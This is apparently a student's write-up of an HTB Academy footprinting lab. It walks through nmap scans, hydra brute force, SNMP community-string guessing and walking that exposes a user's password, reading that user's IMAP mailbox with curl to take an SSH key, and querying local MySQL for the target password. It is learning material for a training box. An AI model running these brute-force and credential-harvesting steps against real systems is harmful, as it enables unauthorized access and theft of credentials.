# 🕵️ Footprinting Lab – Hard · My Write-up

```
 _____           _              _       _   _
|  ___|__   ___ | |_ _ __  _ __(_)_ __ | |_(_)_ __   __ _
| |_ / _ \ / _ \| __| '_ \| '__| | '_ \| __| | '_ \ / _` |
|  _| (_) | (_) | |_| |_) | |  | | | | | |_| | | | | (_| |
|_|  \___/ \___/ \__| .__/|_|  |_|_| |_|\__|_|_| |_|\__, |
                    |_|                             |___/
                 HTB Academy · Footprinting Lab · Hard
```

> 📖 My "read before the exam" notes: what I did, where I went wrong, and which attack vectors worked.

**Legend:** 🟢 worked · 🔴 failed · 🟡 my mistake · 🐇 rabbit hole · 💡 lesson

---

## 📋 Contents

1. Box at a Glance
2. Phase 1 – Recon
    - Step 1 – Nmap (TCP)
3. Phase 2 – Dead Ends
    - Step 2 – Brute-forcing IMAP
    - Step 3 – Talking IMAP by hand
4. Phase 3 – The Breakthrough: SNMP
    - Step 4 – Finding the community string
    - Step 5 – Walking SNMP
5. Phase 4 – Getting In
    - Step 6 – Reading tom's mail
    - Step 7 – SSH as tom
6. Phase 5 – On the Box
    - Step 8 – Privesc checks (not needed)
    - Step 9 – Local MySQL → HTB password
7. Attack Vectors to Remember
8. Key Takeaways

---

## 🎯 Box at a Glance

|||
|---|---|
|**Target**|`NIXHARD` (Ubuntu 20.04)|
|**Goal**|Find the password of user **HTB**|
|**Path**|UDP SNMP → creds in SNMP → IMAP mailbox → SSH key → shell → local MySQL|

```
 TCP: only SSH + mail 🔴
 UDP 161 SNMP ──► community "backup" ──► tom:NMds732Js2761
                                              │
 IMAPS as tom ──► INBOX "KEY" ──► SSH private key ◄┘
                                     │
 SSH as tom ──► MySQL on 127.0.0.1 ──► users DB ──► HTB password 🏁
```

---

## 🔍 Phase 1 – Recon

### Step 1 – Nmap (TCP)

#### What I ran

```bash
nmap -p- 10.129.216.31          # 11 minutes (!)
nmap -sV -sC -p 22,110,143,993,995 10.129.216.31
```

#### What I found

```
22   SSH      OpenSSH 8.2p1 (Ubuntu 20.04)
110  POP3     143 IMAP     993 IMAPS     995 POP3S     (all Dovecot)
```

All the TLS ports used the same **self-signed cert, `CN=NIXHARD`**. Only SSH and mail, and I had no creds for either.

---

## 🐇 Phase 2 – Dead Ends 🐇

### Step 2 – Brute-forcing IMAP

#### What I ran

```bash
hydra -L 'HTB' -e nsr imap://10.129.216.31
```

#### 🟡 Mistakes

- `-L` wants a **file**. For a single username it's `-l HTB`.
- My user list had `Administator` (missing the "r").

#### Result

🔴 Nothing found. I had no usernames worth trying, so brute force was the wrong idea here.

### Step 3 – Talking IMAP by hand

#### What I ran

```
nc 10.129.216.31 143
a1 CAPABILITTY      ← 🟡 typo → BAD
a2 CAPABILITY       ← OK
a3 STARTTLS         ← "Begin TLS negotiation now."  ...and then it hung
```

#### 💡 Why it hung

After `STARTTLS`, the server expects an encrypted handshake, which **nc can't do**. Use:

```bash
openssl s_client -connect <ip>:143 -starttls imap   # upgrade on 143
openssl s_client -connect <ip>:993                  # TLS from the start
```

#### Result

That worked, but without creds there was nothing to read. I also learned that Dovecot disconnects you if you're idle too long.

---

## 📡 Phase 3 – The Breakthrough: SNMP

### Step 4 – Finding the community string

#### 💡 Why I hadn't seen it

TCP was a dead end. **SNMP runs on UDP 161**, which `nmap -p-` (TCP only) doesn't see. My vuln scan even showed `161/tcp closed`, which proves nothing about UDP.

#### What I ran

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt 10.129.202.20
# → [backup] Linux NIXHARD 5.4.0-90-generic ...
```

#### Result

🟢 The community string was **`backup`**.

### Step 5 – Walking SNMP

#### What I ran

```bash
snmpwalk -v2c -c backup 10.129.202.20
```

#### What I found

Hidden in the **NET-SNMP "extend"** section (`1.3.6.1.2.1.25.1.7…`) was a script the admin had wired into SNMP:

```diff
+ Command: /opt/tom-recovery.sh
+ Args:    tom NMds732Js2761
  Output:  chpasswd: (user tom) ... password not changed
```

#### 💡 Lessons

- The number string in the OID (`6.66.65.67.75.85.80`) is ASCII for **"BACKUP"**: the first number is the length, the rest are letter codes.
- Other OIDs returned _"No more variables left in this MIB View"_. That means the community can only see **some branches**. It isn't an error, and the full walk was everything there was.

---

## 🚪 Phase 4 – Getting In

### Step 6 – Reading tom's mail

#### What I ran

```bash
curl -k 'imaps://10.129.202.20/' --user tom:NMds732Js2761
# Notes · Meetings · Important · INBOX
```

#### 🟡 Mistakes

- I forgot the closing `'` in `-X 'STATUS ...`. The shell showed `>` and waited for more input.
- I also left out the `STATUS` keyword.

Correct form:

```bash
curl -k 'imaps://<ip>/' --user tom:<pw> -X 'STATUS INBOX (MESSAGES)'
curl -k 'imaps://<ip>/INBOX;MAILINDEX=1' --user tom:<pw>
```

#### What I found

🟢 The INBOX had an email with the subject **"KEY"**, from `tech@inlanefreight.htb` to tom, containing a full **OpenSSH private key** with no passphrase. The comment at its end decodes to `tom@NIXHARD`.

### Step 7 – SSH as tom

#### What I ran

```bash
chmod 600 tom_key
ssh -i tom_key tom@10.129.202.20
```

#### What I found

- `/opt/tom-recovery.sh` → `echo $1:$2 | chpasswd` (the script from SNMP, which failed because snmpd can't change passwords)
- `id` → `groups=1002(tom),119(mysql)` 👀
- `/etc/mysql/mysql.conf.d/mysqld.cnf` → `bind-address = 127.0.0.1`. MySQL only listens locally, which is why nmap never saw it.

---

## 🏁 Phase 5 – On the Box

### Step 8 – Privesc checks (not needed) 🐇

#### What I ran

My SUID/sudo/capabilities script.

#### Results

|Check|Result|
|---|---|
|SUID|only `at` and `dmcrypt-get-device` flagged as "non-standard"|
|sudo|nothing without a password|
|capabilities|nothing dangerous|

#### 💡 Lessons

- `at` is a **false positive**. It has SUID on Ubuntu by default, and its GTFOBins entry only gives a shell as **the same user**. That's for escaping restricted shells, not for privesc.
- The goal was a password in a database, not root. I didn't need privesc at all.

### Step 9 – Local MySQL → HTB password

#### What tipped me off

`~/.bash_history` showed tom using `mysql -u tom -p`, and it also explained how the "KEY" email got into his Maildir.

#### What I ran

```bash
mysql -u tom -p            # 1st try: ERROR 1045 (access denied), 2nd try: in
mysql> show databases;     # → users  (not a default DB)
```

#### Result

🏁 The HTB user's password was in the `users` database. **Flag captured!**

---

## 🧠 Attack Vectors to Remember

|#|Vector|Key command|
|---|---|---|
|1|SNMP community brute force|`onesixtyone -c snmp.txt <ip>`|
|2|SNMP walk → NET-SNMP extend args|`snmpwalk -v2c -c <comm> <ip>`|
|3|IMAP mailbox reading|`curl -k 'imaps://<ip>/INBOX;MAILINDEX=1' --user u:p`|
|4|SSH key from email|`chmod 600 key; ssh -i key user@ip`|
|5|Local-only MySQL|check `mysqld.cnf` `bind-address`, `id` groups, `.bash_history`|

## ✅ Key Takeaways

- 💡 `nmap -p-` is TCP only → also `sudo nmap -sU --top-ports 100` (SNMP 161!)
- 💡 "No more variables left in this MIB View" = restricted view, not an error
- 💡 STARTTLS + nc = hang → use `openssl s_client -starttls imap`
- 💡 `hydra -L` wants a file; single user is `-l`
- 💡 On a shell: `id` · `~/.bash_history` · `/opt` · configs in `/etc`
- 💡 Goal is a password, not root → skip privesc (`at` SUID was a false positive)

```
   ___________
  |  GG  WP   |
  |___________|
   (\__/) ||
   (•ㅅ•) ||
   / 　 づ
```